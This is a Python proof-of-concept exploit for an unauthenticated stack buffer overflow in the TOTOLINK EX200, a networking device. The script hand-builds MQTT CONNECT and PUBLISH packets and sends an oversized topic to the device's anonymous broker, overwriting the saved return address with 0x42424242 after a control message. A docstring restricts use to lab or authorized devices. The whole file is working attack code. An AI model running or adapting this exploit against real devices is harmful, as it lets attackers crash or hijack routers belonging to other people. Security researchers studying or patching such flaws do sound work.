#!/usr/bin/env python3
"""TOTOLINK EX200 - unauthenticated stack overflow via MQTT topic segment.

Publishes a control topic and an overflowing topic to the device's anonymous
broker.  Only use against a lab instance or a device you own / are authorized to
test.
"""
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "192.168.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1883


def publish(topic, payload=b"x"):
    # minimal MQTT 3.1.1 CONNECT/PUBLISH, anonymous
    def enc_len(n):
        out = b""
        while True:
            b = n % 128
            n //= 128
            out += bytes([b | (0x80 if n else 0)])
            if not n:
                return out
    def s(x):
        return len(x).to_bytes(2, "big") + x
    import socket
    c = socket.create_connection((HOST, PORT), timeout=8)
    payload_c = s(b"MQTT") + bytes([4, 2]) + (30).to_bytes(2, "big") + s(b"poc")
    c.sendall(b"\x10" + enc_len(len(payload_c)) + payload_c)
    c.recv(4)
    body = s(topic.encode()) + payload
    c.sendall(b"\x30" + enc_len(len(body)) + body)
    c.close()
    print("published", len(topic), "byte topic")


if __name__ == "__main__":
    publish("totolink/router/x/" + "A" * 32)                 # control
    publish("totolink/router/x/" + "A" * 84 + "BBBB")        # saved RA = 0x42424242
